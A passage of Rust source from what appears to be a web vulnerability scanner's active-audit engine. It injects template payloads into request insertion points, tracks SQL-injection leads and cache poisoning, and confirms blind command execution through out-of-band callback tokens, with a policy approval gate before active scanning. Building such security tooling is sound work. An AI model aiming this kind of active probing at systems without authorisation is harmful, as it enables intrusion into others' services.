fn template_matches(tpl: &AuditTemplate, random: &str, probe: &Probe) -> (bool, String) {
    evaluate_yaml_template(
        &tpl.with_random(random),
        probe.status,
        &probe.headers,
        &probe.body,
    )
    .map_or_else(|e| (false, e), |r| (r.matched, r.evidence))
}

/// Run one custom active check on `req` (request scope) or one insertion point; every probe is
/// appended to `steps`. Returns the first match.
async fn custom_check(
    scan: &mut Scan<'_, '_>,
    tpl: &AuditTemplate,
    req: &AuditRequest,
    point: Option<&InsertionPoint>,
    base: &Baseline,
    steps: &mut Vec<CustomCheckStep>,
) -> Option<(Found, InsertionPoint)> {
    let active = tpl.active.as_ref()?;
    if active.baseline_must_not_match
        && template_matches(tpl, &canary(&format!("{}baseline", tpl.id)), &base.probe).0
    {
        return None;
    }
    let seed = format!(
        "{}{}{}",
        tpl.id,
        req.url,
        point.map_or("", |p| p.name.as_str())
    );
    let probes: Vec<(AuditRequest, String, String, InsertionPoint)> = match (active.scope, point) {
        (ActiveScope::InsertionPoint, Some(point)) => active
            .payloads
            .iter()
            .enumerate()
            .filter_map(|(i, payload)| {
                let random = canary(&format!("{seed}{i}"));
                let value = payload
                    .replace("{{base}}", &point.base_value)
                    .replace("{{random}}", &random);
                Some((inject(req, point, &value)?, value, random, point.clone()))
            })
            .collect(),
        (ActiveScope::Request, None) => {
            let url = Url::parse(&req.url).ok()?;
            active
                .requests
                .iter()
                .enumerate()
                .map(|(i, spec)| {
                    let random = canary(&format!("{seed}{i}"));
                    let path = spec
                        .path
                        .replace("{{path}}", url.path())
                        .replace("{{random}}", &random);
                    let mut target = url.clone();
                    let (p, q) = path
                        .split_once('?')
                        .map_or((path.as_str(), None), |(p, q)| (p, Some(q)));
                    target.set_path(p);
                    target.set_query(q);
                    let mut headers = req.headers.clone();
                    headers.remove("content-length");
                    for (k, v) in &spec.headers {
                        headers.set(k, v.replace("{{random}}", &random));
                    }
                    let probe = AuditRequest {
                        method: spec.method.clone().unwrap_or_else(|| req.method.clone()),
                        url: target.into(),
                        headers,
                        body: spec.body.as_ref().map_or_else(
                            || req.body.clone(),
                            |b| b.replace("{{random}}", &random).into_bytes(),
                        ),
                    };
                    let point = InsertionPoint {
                        kind: InsertionKind::PathSegment,
                        // Not the filled path: a finding is known by this name after a restart too.
                        name: spec.path.replace("{{path}}", url.path()),
                        base_value: String::new(),
                        position: 0,
                    };
                    (probe, path, random, point)
                })
                .collect()
        }
        _ => return None,
    };
    for (probe_req, payload, random, point) in probes {
        let tested = match active.scope {
            ActiveScope::InsertionPoint => tested_slot(point.kind, &point.name),
            ActiveScope::Request => probe_req
                .headers
                .iter()
                .filter(|(name, value)| req.headers.get(name) != Some(*value))
                .map(|(name, _)| Slot::Header(name.to_string()))
                .collect(),
        };
        let probe = scan.send_testing(&probe_req, tested).await;
        let (matched, evidence) = probe.as_ref().map_or((false, String::new()), |p| {
            template_matches(tpl, &random, p)
        });
        steps.push(CustomCheckStep {
            insertion_point: (active.scope == ActiveScope::InsertionPoint)
                .then(|| point.name.clone()),
            payload: payload.clone(),
            method: probe_req.method.clone(),
            url: probe_req.url.clone(),
            status: probe.as_ref().map(|p| p.status),
            length: probe.as_ref().map_or(0, |p| p.body.len()),
            matched,
            evidence: evidence.clone(),
            traffic_id: probe.as_ref().map(|p| p.traffic_id),
        });
        let probe = probe?;
        if matched {
            return Some((
                Found {
                    confidence: Confidence::Firm,
                    payload,
                    evidence: vec![evidence],
                    detail: if tpl.description.is_empty() {
                        format!("Custom check '{}' matched the probe response.", tpl.name)
                    } else {
                        tpl.description.clone()
                    },
                    exchanges: vec![ProofExchange::attack(probe.traffic_id)],
                },
                point,
            ));
        }
    }
    None
}

/// Test bench: run one custom active check against one request and report every probe. Nothing
/// is stored as a finding.
pub async fn test_custom_check(
    tpl: &AuditTemplate,
    req: &AuditRequest,
    test_headers: &[String],
    ctx: AttackContext<'_>,
    control: &AttackControl,
) -> CustomCheckTestReport {
    let _work = policy::stop::begin(policy::stop::WorkKind::Scan);
    let mut report = CustomCheckTestReport::default();
    if tpl.active.is_none() {
        report.error =
            Some("This check has no active section; it only runs over recorded traffic.".into());
        return report;
    }
    if let PolicyDecision::Deny { reason } | PolicyDecision::RequireApproval { reason } = ctx
        .policy
        .evaluate_action_risk(ActionRisk::Active, "custom_check_test")
    {
        report.error = Some(reason);
        return report;
    }
    let mut scan = Scan::new(ctx, control, 500);
    let Some(base) = scan.baseline(req).await else {
        report.error = Some(scan.no_baseline());
        return report;
    };
    report.baseline_status = Some(base.probe.status);
    report.baseline_matched =
        template_matches(tpl, &canary(&format!("{}baseline", tpl.id)), &base.probe).0;
    let points: Vec<Option<InsertionPoint>> = if scope_of(tpl) == ActiveScope::Request {
        vec![None]
    } else {
        insertion_points(req, test_headers, usize::MAX)
            .into_iter()
            .map(Some)
            .collect()
    };
    for point in points {
        if scan.over().is_some() {
            break;
        }
        if let Some((found, point)) = custom_check(
            &mut scan,
            tpl,
            req,
            point.as_ref(),
            &base,
            &mut report.steps,
        )
        .await
        {
            report
                .issues
                .push(AuditIssue::custom(tpl, req, point, found));
        }
    }
    report.requests_sent = scan.sent;
    report.error = scan.dead_failure();
    report
}

fn script_context(body: &str, needle: &str) -> bool {
    let Some(at) = body.find(needle) else {
        return false;
    };
    let before = body[..at].to_ascii_lowercase();
    match (before.rfind("<script"), before.rfind("</script")) {
        (Some(open), Some(close)) => open > close,
        (Some(_), None) => true,
        _ => false,
    }
}

/// Fingerprint of a finding in one parameter of a page. The parameter rides in the query, so two
/// vulnerable parameters on one path stay separate; the query the page was asked with does not
/// count. `origin` is the server as [`finding_origin`] gives it.
#[must_use]
pub fn parameter_fingerprint(class: &str, origin: &str, path: &str, parameter: &str) -> String {
    let path = path.split('?').next().unwrap_or(path);
    let parameter: String = url::form_urlencoded::byte_serialize(parameter.as_bytes()).collect();
    compute_finding_fingerprint(class, origin, &format!("{path}?{parameter}="))
}

/// In the summary of every finding this scan writes, and of no other.
const SCAN_SUMMARY: &str = "\nInsertion point: ";

/// How sure a summary this scan wrote says it is.
fn told_confidence(summary: &str) -> Option<Confidence> {
    let (_, written) = summary.split_once(SCAN_SUMMARY)?;
    let said = written
        .lines()
        .find_map(|line| line.strip_prefix("Confidence: "))?;
    [Confidence::Certain, Confidence::Firm, Confidence::Tentative]
        .into_iter()
        .find(|one| format!("{one:?}") == said)
}

/// Store `issue` as a finding, or as one more sighting of the finding it repeats, and attach its
/// exchanges. The finding's id, and whether its evidence could be stored.
fn persist(store: &WorkspaceStore, issue: &AuditIssue) -> Option<(String, Result<(), StoreError>)> {
    let (asset, fingerprint) = fingerprint_of(issue)?;
    let class = issue.class();
    let id = format!("scan-{}", fingerprint_id(&fingerprint));
    let title = format!("{} in `{}`", issue.title, issue.insertion_point.name);
    let lead_title = format!("{SQL_LEAD_TITLE} in `{}`", issue.insertion_point.name);
    let now_ms = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| i64::try_from(d.as_millis()).unwrap_or(i64::MAX));
    // Every SQL check has the same class: a lead and the injection it turns out to be are one
    // finding, which keeps the first title unless told.
    let known = store
        .find_finding_by_fingerprint(&fingerprint)
        .ok()
        .flatten()
        .and_then(|id| store.get_finding(&id).ok().flatten());
    // What an agent or a proof wrote stays as it is, and so does a severity set on it: the scan
    // only adds its evidence. An agent may have written over a scan's own finding, which keeps
    // its id. One that nobody but the proof gate dismissed is reopened below.
    let (dismissed, evidence) = match &known {
        Some(known) => (
            store.dismissed_by_gate(&known.id).ok()?,
            store.list_finding_evidence(Some(&known.id)).ok()?,
        ),
        None => (false, Vec::new()),
    };
    let by_check = format!("{}: ", issue.title);
    let kept = evidence.iter().any(|row| row.note.starts_with(&by_check));
    if let Some(known) = &known
        && (!known.id.starts_with("scan-")
            || !known.summary.contains(SCAN_SUMMARY)
            || known.status == "verified")
        && !dismissed
    {
        let mut stored = seen_again(store, &known.id, issue, now_ms);
        if !kept {
            stored = stored.and(attach_evidence(store, &known.id, issue, now_ms));
        }
        return Some((known.id.clone(), stored));
    }
    // The text names exchanges kept as evidence, of this check or of another that proved the
    // same. Seen again, text and evidence stay as they are; where they came apart, where this
    // proof is surer, or where the finding opens again, both are the new ones.
    let told = known.as_ref().filter(|known| {
        let shown = |row: &FindingEvidenceRecord| Some(row.traffic_id) == known.traffic_id;
        let surer = told_confidence(&known.summary).is_some_and(|was| issue.confidence < was);
        kept && !dismissed && !surer && evidence.iter().any(shown)
    });
    let told = told.map(|known| (known.summary.clone(), known.traffic_id));
    let known_is_lead = known
        .as_ref()
        .is_some_and(|known| known.title == lead_title);
    if issue.is_sql_lead()
        && !known_is_lead
        && let Some(proven) = known
    {
        let noted = seen_again(store, &proven.id, issue, now_ms);
        return Some((proven.id, noted));
    }
    let summary = format!(
        "{}\n\nURL: {} {}{SCAN_SUMMARY}{:?} `{}`\nPayload: {}\nConfidence: {:?}\nEvidence: {}\nProof traffic: {}",
        issue.detail,
        issue.method,
        issue.url,
        issue.insertion_point.kind,
        issue.insertion_point.name,
        issue.payload,
        issue.confidence,
        if issue.evidence.is_empty() {
            "differential timing/length (see proof requests)".into()
        } else {
            issue.evidence.join(" | ")
        },
        issue
            .exchanges
            .iter()
            .map(|exchange| format!("#{} ({})", exchange.traffic_id, exchange.role.label()))
            .collect::<Vec<_>>()
            .join(", "),
    );
    let seen_before = told.is_some();
    let (summary, traffic_id) = told.unwrap_or_else(|| (summary, issue.proof()));
    let record = FindingRecord {
        id,
        title,
        severity: issue.severity.clone(),
        vuln_class: class,
        status: "candidate".into(),
        asset_id: Some(asset),
        traffic_id,
        summary,
        poc_script: None,
        created_at_ms: now_ms,
    };
    let (id, _) = store
        .upsert_finding_dedup_with_fingerprint(&record, &fingerprint, VerdictSource::Scan)
        .ok()?;
    let retitled = if known_is_lead && !issue.is_sql_lead() {
        store.get_finding(&id).and_then(|merged| {
            merged.map_or(Ok(()), |merged| {
                store.upsert_finding(
                    &FindingRecord {
                        title: record.title,
                        ..merged
                    },
                    VerdictSource::Scan,
                )
            })
        })
    } else {
        Ok(())
    };
    // A finding a person judged keeps its text, so a check's evidence is added to it once.
    let written = || {
        let now = store.get_finding(&id);
        now.is_ok_and(|now| now.is_some_and(|now| now.traffic_id == issue.proof()))
    };
    let attached = if seen_before || (kept && !written()) {
        Ok(())
    } else {
        attach_evidence(store, &id, issue, now_ms)
    };
    Some((id, attached.and(retitled)))
}

/// Note that the scan came to the known finding `finding_id` again: a person who called it fixed
/// is shown that.
fn seen_again(
    store: &WorkspaceStore,
    finding_id: &str,
    issue: &AuditIssue,
    now_ms: i64,
) -> Result<(), StoreError> {
    store
        .note_machine_result(
            finding_id,
            MachineResult::Found,
            VerdictSource::Scan,
            &issue.title,
            now_ms,
        )
        .map(drop)
}

/// Attach the issue's exchanges to the finding as claims (L1).
fn attach_evidence(
    store: &WorkspaceStore,
    finding_id: &str,
    issue: &AuditIssue,
    now_ms: i64,
) -> Result<(), StoreError> {
    for exchange in &issue.exchanges {
        store.bind_finding_evidence(&FindingEvidenceRecord {
            id: 0,
            finding_id: finding_id.to_string(),
            traffic_id: exchange.traffic_id,
            poe_level: "L1".into(),
            note: format!("{}: {}", issue.title, exchange.role.label()),
            created_at_ms: now_ms,
        })?;
    }
    Ok(())
}

/// What an audit did with an exact request, for the next one like it.
#[derive(Default)]
struct Audited {
    /// Its points by kind, name and position. A cookie has no position: the order they come in
    /// says nothing.
    points: BTreeSet<(InsertionKind, String, usize)>,
    seen: bool,
    done: bool,
    /// Which request it was, the latest of them.
    index: usize,
}

/// An out-of-band check whose answer waits for callbacks.
struct Waiting {
    request: usize,
    point: InsertionPoint,
    base: i64,
    refusal: Option<TryReason>,
    role: Role,
    watch: Watch,
    /// A callback came for it: what it found is recorded already.
    answered: bool,
}

/// Write the tries of a request, keeping the first reason one could not be.
fn write(ledger: &mut RequestTries, store: &WorkspaceStore, unwritten: &mut Option<String>) {
    if let Err(why) = ledger.write(store) {
        unwritten.get_or_insert(why);
    }
}

/// Audit every base request. Issues are stored as findings (deduplicated) and streamed through
/// `on_event` as they are confirmed. An input that is not tested, whatever the ending, is in
/// [`AuditReport::untested`].
pub async fn run_active_audit<F>(
    requests: &[AuditRequest],
    cfg: &ActiveAuditConfig,
    ctx: AttackContext<'_>,
    control: &AttackControl,
    mut on_event: F,
) -> AuditReport
where
    F: FnMut(AuditEvent),
{
    let _work = policy::stop::begin(policy::stop::WorkKind::Scan);
    let mut report = AuditReport {
        items_total: requests.len(),
        items_done: 0,
        requests_sent: 0,
        issues: Vec::new(),
        untested: Untested::default(),
        ending: ScanEnding::Completed,
        warning: None,
        folded: Vec::new(),
    };
    let mut noise = Noise {
        max: cfg.max_repeats,
        seen: BTreeMap::new(),
    };
    // A header the relocation would refuse on every request is said once.
    let refused_places: Vec<String> = cfg
        .relocations
        .iter()
        .filter_map(|place| match place {
            RelocationPlace::Header(name) => validate_custom_header_name(name).err(),
            RelocationPlace::Query | RelocationPlace::Form | RelocationPlace::Json => None,
        })
        .map(|why| format!("Parameters were not moved: {why}."))
        .collect();
    let exec = AuditExecutionConfig::for_strategy(cfg.strategy).clamped();
    let mut frequent = FrequentInsertionPointTracker::new(exec.max_frequent_param_occurrences);
    let checks: Vec<CheckId> = CheckId::ALL
        .into_iter()
        .filter(|c| cfg.checks.is_empty() || cfg.checks.contains(c))
        .filter(|c| !(c.is_timing() && cfg.strategy == AuditStrategy::Fast))
        .collect();
    let mut scan = Scan::new(ctx, control, cfg.max_requests.clamp(1, MAX_AUDIT_REQUESTS));
    scan.account = cfg.account.as_ref();
    if let PolicyDecision::Deny { reason } | PolicyDecision::RequireApproval { reason } = ctx
        .policy
        .evaluate_action_risk(ActionRisk::Active, "active_audit")
    {
        scan.halted = Some(ScanEnding::Refused { reason });
    }
    let run = format!("scan-{}", run_id());
    let mut oast = OastWatch {
        source: OastSource::of(cfg).filter(|_| checks.contains(&CheckId::OutOfBand)),
        run: run.clone(),
        requests,
        request: 0,
        base: None,
        role: Role::Unknown,
        account: cfg.account.as_ref().map(|account| account.name.as_str()),
        tokens: Vec::new(),
        moved: None,
    };
    // While it is held, the callbacks of this run are for this run to make issues of.
    let waits = oast
        .source
        .is_some()
        .then(|| ctx.store.begin_oast_run(run.clone()));
    // From now on it is asked as often as callbacks may come.
    let lost = match &oast.source {
        Some(OastSource::Server(server, _)) => server.scan_begins(),
        _ => ctx.store.missed_oast_callbacks(),
    };
    // The inputs counted as not tested before their callbacks are looked at.
    let mut listed: Vec<(usize, InsertionPoint)> = Vec::new();
    let (request_checks, point_checks): (Vec<&AuditTemplate>, Vec<&AuditTemplate>) = cfg
        .custom_checks
        .iter()
        .filter(|t| t.active.is_some())
        .partition(|t| scope_of(t) == ActiveScope::Request);
    let mut audited: BTreeMap<(&str, &str, &[u8]), Audited> = BTreeMap::new();
    let unsent = Refusals::default();
    let mut unwritten: Option<String> = None;
    let identities = SavedIdentities::load(ctx.store);
    // Out-of-band checks say nothing until their callbacks had time to come.
    let mut waiting: Vec<Waiting> = Vec::new();
    // The requests tested to the end, each by the one it repeats.
    let mut finished: Vec<usize> = Vec::new();

    // Once the scan is over, the requests left are still gone through, to list their inputs.
    for (index, req) in requests.iter().enumerate() {
        // The request before this one had answers that say nothing: it was not tested to the end.
        if std::mem::take(&mut scan.dead) {
            report
                .untested
                .add_request(&requests[index - 1], UntestedReason::SignInFailed);
        }
        let Places {
            mut points,
            mut over_limit,
            uncounted,
            unreadable,
        } = limited_points(req, &cfg.test_headers);
        // Identical method + URL + body is audited once: only an input the earlier request did
        // not carry (another cookie) is left to test.
        let earlier = audited
            .entry((&req.method, &req.url, &req.body))
            .or_default();
        let identity = |p: &InsertionPoint| {
            let position = match p.kind {
                InsertionKind::Cookie => 0,
                _ => p.position,
            };
            (p.kind, p.name.clone(), position)
        };
        points.retain(|p| !earlier.points.contains(&identity(p)));
        over_limit.retain(|p| !earlier.points.contains(&identity(p)));
        earlier.points.extend(over_limit.iter().map(identity));
        report
            .untested
            .add(req, &over_limit, UntestedReason::OverRequestLimit);
        if !earlier.seen {
            report
                .untested
                .add_uncounted(uncounted, UntestedReason::OverRequestLimit);
            report
                .untested
                .add_uncounted(unreadable, UntestedReason::Unreadable);
        }
        if earlier.seen && points.is_empty() {
            finished.extend(earlier.done.then_some(earlier.index));
            continue;
        }
        // What the earlier request did not finish leaves this one unfinished too.
        let mut done = !earlier.seen || earlier.done;
        earlier.seen = true;
        earlier.index = index;
        earlier.done = false;
        earlier.points.extend(points.iter().map(identity));
        let mut ledger = RequestTries::new(req, &run, &identities);
        ledger.not_run(&over_limit, UntestedReason::OverRequestLimit);

        let inputs = points.len();
        let kept = inputs.min(exec.max_insertion_points_per_request);
        report
            .untested
            .add(req, &points[kept..], UntestedReason::OverRequestLimit);
        ledger.not_run(&points[kept..], UntestedReason::OverRequestLimit);
        points.truncate(kept);
        let route = Url::parse(&req.url)
            .ok()
            .map(|url| AuditRoute::new(&req.method, &url));
        if let Some(route) = &route {
            points.retain(|p| match frequent.skip(route, p) {
                Some(reason) => {
                    report.untested.add(req, std::slice::from_ref(p), reason);
                    ledger.not_run(std::slice::from_ref(p), reason);
                    false
                }
                None => true,
            });
        }
        let mut moved: Vec<Moved> = Vec::new();
        for (source, point) in points.iter().enumerate() {
            for place in &cfg.relocations {
                if let Some((to, at)) = relocate(req, point, place)
                    && !moved.iter().any(|m| m.req == to && m.point == at)
                {
                    let note = format!(
                        " Reached by moving `{}` from {} to {} (`{}`).",
                        point.name,
                        place_name(point.kind),
                        place_name(at.kind),
                        at.name
                    );
                    moved.push(Moved {
                        req: to,
                        point: at,
                        source,
                        note,
                    });
                }
            }
        }
        // Moved parameters share the strategy's limit of inputs in one request.
        let room = exec.max_insertion_points_per_request - points.len();
        for over in moved.drain(room.min(moved.len())..) {
            report.untested.add(
                &over.req,
                std::slice::from_ref(&over.point),
                UntestedReason::OverRequestLimit,
            );
        }
        let whole_request = !request_checks.is_empty()
            || (checks.contains(&CheckId::CachePoisoning)
                && req.method.eq_ignore_ascii_case("GET"));
        if points.is_empty() && inputs > 0 && !whole_request {
            earlier.done = done;
            finished.extend(done.then_some(index));
            write(&mut ledger, ctx.store, &mut unwritten);
            continue;
        }
        if let Some(reason) = scan.over() {
            if points.is_empty() {
                report.untested.add_request(req, reason);
                ledger.request_not_run(reason);
            }
            report.untested.add(req, &points, reason);
            ledger.not_run(&points, reason);
            for m in &moved {
                report
                    .untested
                    .add(&m.req, std::slice::from_ref(&m.point), reason);
            }
            write(&mut ledger, ctx.store, &mut unwritten);
            continue;
        }

        oast.request = index;
        on_event(AuditEvent::Item {
            index,
            total: requests.len(),
            url: req.url.clone(),
            insertion_points: points.len() + moved.len(),
        });
        scan.missed = None;
        scan.refused = None;
        let Some(base) = scan.baseline(req).await else {
            if let Some(refused) = scan.refused.take() {
                unsent.note(refused);
            }
            let reason = scan.missed.take().unwrap_or(UntestedReason::NoAnswer);
            if points.is_empty() {
                report.untested.add_request(req, reason);
                ledger.request_not_run(reason);
            }
            report.untested.add(req, &points, reason);
            ledger.not_run(&points, reason);
            for m in &moved {
                report
                    .untested
                    .add(&m.req, std::slice::from_ref(&m.point), reason);
            }
            write(&mut ledger, ctx.store, &mut unwritten);
            for point in &points {
                if let Some(route) = &route {
                    frequent.not_tested(route, point);
                }
            }
            continue;
        };
        ledger.base = Some(base.probe.traffic_id);
        // What went out, with what session rules and the vault put on it.
        if let Ok(Some(sent)) = ctx.store.get_traffic_by_id(base.probe.traffic_id)
            && let Ok(headers) = HeaderList::from_json(&sent.request_headers_json)
        {
            ledger.role = request_role(&req.method, &req.url, &headers, &req.body, &identities);
        }
        ledger.refusal = if base.probe.dead {
            Some(TryReason::SessionExpired)
        } else {
            base.refusal.clone().or_else(|| {
                (base.rejected && cfg.form_requests.contains(req))
                    .then_some(TryReason::BaselineRejected)
            })
        };
        oast.base = ledger.base;
        oast.role = ledger.role.clone();
        // A sign-in that is over is said as such, when the next request is reached. A page
        // that is not there was answered: nothing turned the sender away.
        let refused =
            !base.probe.dead && !matches!(ledger.refusal, None | Some(TryReason::BaselineNotFound));
        if refused {
            done = false;
            if points.is_empty() {
                report.untested.add_request(req, UntestedReason::Refused);
            }
        }
        if checks.contains(&CheckId::CachePoisoning) {
            scan.watch = Some(Watch::default());
            let found = cache_poisoning(&mut scan, req).await;
            let watch = scan.watch.take().unwrap_or_default();
            let name = CheckId::CachePoisoning.slug();
            match found {
                Some((found, point)) => {
                    ledger.issue(None, name, false, &found.exchanges);
                    ledger.found(emit_issue(
                        ctx,
                        &mut on_event,
                        &mut report,
                        &mut noise,
                        AuditIssue::new(CheckId::CachePoisoning, req, point, found)
                            .beside(base.probe.traffic_id),
                        cfg.account.as_ref(),
                    ));
                }
                None => ledger.clean(None, name, &watch),
            }
        }
        for tpl in &request_checks {
            scan.watch = Some(Watch::default());
            let found = custom_check(&mut scan, tpl, req, None, &base, &mut Vec::new()).await;
            let watch = scan.watch.take().unwrap_or_default();
            match found {
                Some((found, point)) => {
                    ledger.issue(None, &tpl.id, false, &found.exchanges);
                    // A check of another path has nothing to compare with the request as it was.
                    let same = Url::parse(&req.url)
                        .is_ok_and(|url| point.name.split('?').next() == Some(url.path()));
                    let mut issue = AuditIssue::custom(tpl, req, point, found);
                    if same {
                        issue = issue.beside(base.probe.traffic_id);
                    }
                    ledger.found(emit_issue(
                        ctx,
                        &mut on_event,
                        &mut report,
                        &mut noise,
                        issue,
                        cfg.account.as_ref(),
                    ));
                }
                None => ledger.clean(None, &tpl.id, &watch),
            }
        }
        if let Some(reason) = scan.missed.take() {
            done = false;
            report.untested.add_request(req, reason);
        }
        // A check proven on a parameter is not tried again where it was moved to.
        let mut proven: Vec<(usize, &str)> = Vec::new();
        for at in 0..points.len() + moved.len() {
            let relocated = at.checked_sub(points.len()).map(|i| &moved[i]);
            if let Some(reason) = scan.over() {
                done = false;
                let rest = &points[at.min(points.len())..];
                report.untested.add(req, rest, reason);
                ledger.not_run(rest, reason);
                for m in &moved[at.saturating_sub(points.len())..] {
                    report
                        .untested
                        .add(&m.req, std::slice::from_ref(&m.point), reason);
                }
                break;
            }
            let (source, req, point) = match relocated {
                Some(m) => (m.source, &m.req, &m.point),
                None => (at, req, &points[at]),
            };
            let note = relocated.map_or("", |m| m.note.as_str());
            oast.moved = relocated.map(|m| MovedFrom {
                req: m.req.clone(),
                note: m.note.clone(),
            });
            // A moved parameter makes another request, compared with its own unchanged answer.
            let moved_base;
            let base = if relocated.is_some() {
                let Some(answer) = scan.baseline(req).await else {
                    done = false;
                    let reason = scan.missed.take().unwrap_or(UntestedReason::NoAnswer);
                    report
                        .untested
                        .add(req, std::slice::from_ref(point), reason);
                    continue;
                };
                moved_base = answer;
                &moved_base
            } else {
                &base
            };
            let answered = scan.answered;
            // A lead waits for the checks that may prove it.
            let mut lead = None;
            let mut flagged = false;
            for &check in &checks {
                if relocated.is_some() && proven.contains(&(source, check.slug())) {
                    continue;
                }
                scan.watch = Some(Watch::default());
                let expected = oast.tokens.len();
                let found = run_check(&mut scan, check, cfg, req, point, base, &mut oast).await;
                let watch = scan.watch.take().unwrap_or_default();
                // Coverage is kept for the inputs the request has, not the places tried.
                if found.is_none() && relocated.is_none() {
                    if oast.tokens.len() > expected {
                        waiting.push(Waiting {
                            request: index,
                            point: point.clone(),
                            base: base.probe.traffic_id,
                            refusal: ledger.refusal.clone(),
                            role: ledger.role.clone(),
                            watch,
                            answered: false,
                        });
                    } else {
                        ledger.clean(Some(point), check.slug(), &watch);
                    }
                }
                if let Some(mut found) = found {
                    flagged = true;
                    found.detail.push_str(note);
                    let is_lead = is_sql_lead(check, found.confidence);
                    ledger.issue(Some(point), check.slug(), is_lead, &found.exchanges);
                    let issue = AuditIssue::new(check, req, point.clone(), found)
                        .beside(base.probe.traffic_id);
                    if is_lead {
                        lead = Some(issue);
                        continue;
                    }
                    if matches!(check, CheckId::SqlBoolean | CheckId::SqlTime) {
                        lead = None;
                    }
                    proven.push((source, check.slug()));
                    ledger.found(emit_issue(
                        ctx,
                        &mut on_event,
                        &mut report,
                        &mut noise,
                        issue,
                        cfg.account.as_ref(),
                    ));
                }
            }
            if let Some(lead) = lead {
                emit_issue(
                    ctx,
                    &mut on_event,
                    &mut report,
                    &mut noise,
                    lead,
                    cfg.account.as_ref(),
                );
            }
            for tpl in &point_checks {
                if relocated.is_some() && proven.contains(&(source, tpl.id.as_str())) {
                    continue;
                }
                scan.watch = Some(Watch::default());
                let found =
                    custom_check(&mut scan, tpl, req, Some(point), base, &mut Vec::new()).await;
                let watch = scan.watch.take().unwrap_or_default();
                match found {
                    Some((mut found, at)) => {
                        flagged = true;
                        found.detail.push_str(note);
                        proven.push((source, tpl.id.as_str()));
                        ledger.issue(Some(point), &tpl.id, false, &found.exchanges);
                        ledger.found(emit_issue(
                            ctx,
                            &mut on_event,
                            &mut report,
                            &mut noise,
                            AuditIssue::custom(tpl, req, at, found).beside(base.probe.traffic_id),
                            cfg.account.as_ref(),
                        ));
                    }
                    None if relocated.is_none() => ledger.clean(Some(point), &tpl.id, &watch),
                    None => {}
                }
            }
            // Where nothing was found on a refused request, nothing was tested either.
            let unheard =
                (refused && !flagged && relocated.is_none()).then_some(UntestedReason::Refused);
            if let Some(reason) = scan.missed.take().or(unheard) {
                done = false;
                report
                    .untested
                    .add(req, std::slice::from_ref(point), reason);
                listed.push((index, point.clone()));
                // One answered in part was a try, or a target that drops some probes would lift
                // the limit.
                if (scan.answered == answered || reason == UntestedReason::Refused)
                    && relocated.is_none()
                    && let Some(route) = &route
                {
                    frequent.not_tested(route, point);
                }
            }
            on_event(AuditEvent::Progress {
                requests_sent: scan.sent,
            });
        }
        earlier.done = done;
        finished.extend(done.then_some(index));
        write(&mut ledger, ctx.store, &mut unwritten);
    }
    if std::mem::take(&mut scan.dead)
        && let Some(last) = requests.last()
    {
        report
            .untested
            .add_request(last, UntestedReason::SignInFailed);
    }

    // Out-of-band callbacks arrive asynchronously; give late ones a moment, then match tokens.
    let mut unheard: Option<String> = None;
    if !oast.tokens.is_empty() {
        let server = oast.source.as_ref().map_or("", OastSource::server);
        if !control.is_stopped() {
            let heard = async {
                let asked = match &oast.source {
                    Some(OastSource::Server(server, zone)) => Some((server, zone)),
                    _ => None,
                };
                // A callback server writes down what it gets before it hands it over.
                let moment = if asked.is_some() { 5 } else { 2 };
                tokio::time::sleep(std::time::Duration::from_secs(moment)).await;
                match asked {
                    Some((server, zone)) => server.caught_up(zone, lost).await,
                    None if ctx.store.missed_oast_callbacks() != lost => Err(Unheard::Unwritten),
                    None => Ok(()),
                }
            };
            tokio::select! {
                heard = heard => unheard = heard.err().map(|why| why.to_string()),
                () = control.stopped() => {}
            }
        }
        // A command that ran in more than one form is one issue. With each, whether nothing of
        // it is left to store.
        let mut called: Vec<(CheckId, usize, InsertionPoint, bool)> = Vec::new();
        let mut silent: Vec<&OastToken> = Vec::new();
        for expected in &oast.tokens {
            let token = &expected.token;
            let found = ctx.store.first_oast_hit(token).and_then(|hit| {
                let Some(hit) = hit.map(|hit| hit.callback) else {
                    return Ok(None);
                };
                let proof = late::proof(ctx.store, token, &hit, !server.is_empty())?;
                Ok(Some((hit, proof)))
            });
            let (hit, proof) = match found {
                Ok(Some(found)) => found,
                Ok(None) => {
                    silent.push(expected);
                    continue;
                }
                Err(e) => {
                    unheard.get_or_insert_with(|| e.to_string());
                    silent.push(expected);
                    continue;
                }
            };
            let of = called.iter().find(|(check, request, point, _)| {
                (*check, *request, point) == (expected.check, expected.request, &expected.point)
            });
            if let Some((.., settled)) = of {
                if *settled {
                    let _ = ctx.store.settle_oast_payload(token);
                }
                continue;
            }
            let mut late = RequestTries::new(&requests[expected.request], &run, &identities);
            if let Some(waited) = waiting
                .iter_mut()
                .find(|w| w.request == expected.request && w.point == expected.point)
            {
                late.base = Some(waited.base);
                late.role = waited.role.clone();
                waited.answered |= expected.check == CheckId::OutOfBand;
            }
            late.issue(Some(&expected.point), expected.check.slug(), false, &proof);
            let detail = late::detail_of(&hit, server)
                + expected.moved.as_ref().map_or("", |m| m.note.as_str());
            let mut issue = AuditIssue::new(
                expected.check,
                expected
                    .moved
                    .as_ref()
                    .map_or(&requests[expected.request], |m| &m.req),
                expected.point.clone(),
                Found {
                    confidence: Confidence::Certain,
                    payload: expected.payload.clone(),
                    evidence: vec![token.clone()],
                    detail,
                    exchanges: proof,
                },
            );
            if let Some(base) = expected.base {
                issue = issue.beside(base);
            }
            let emitted = emit(
                ctx,
                &mut on_event,
                &mut report,
                &mut noise,
                issue,
                cfg.account.as_ref(),
            );
            // Not before it is stored: what is not settled is made an issue of again.
            if emitted.settled {
                let _ = ctx.store.settle_oast_payload(token);
            }
            called.push((
                expected.check,
                expected.request,
                expected.point.clone(),
                emitted.settled,
            ));
            late.found(emitted.finding);
            write(&mut late, ctx.store, &mut unwritten);
        }

        // Nobody knows who else called, so nothing that was not called for is clean.
        let stopped = control.is_stopped();
        if stopped || unheard.is_some() {
            let reason = if stopped {
                UntestedReason::Stopped
            } else {
                UntestedReason::CallbacksUnknown
            };
            let mut unsure: Vec<(usize, &InsertionPoint)> = Vec::new();
            for expected in silent {
                let of = (expected.request, &expected.point);
                if unsure.contains(&of)
                    || called.iter().any(|(check, request, point, _)| {
                        (*check, *request, point) == (expected.check, of.0, of.1)
                    })
                {
                    continue;
                }
                unsure.push(of);
                if listed
                    .iter()
                    .any(|(request, point)| (*request, point) == of)
                {
                    continue;
                }
                report.untested.add(
                    expected
                        .moved
                        .as_ref()
                        .map_or(&requests[expected.request], |m| &m.req),
                    std::slice::from_ref(&expected.point),
                    reason,
                );
            }
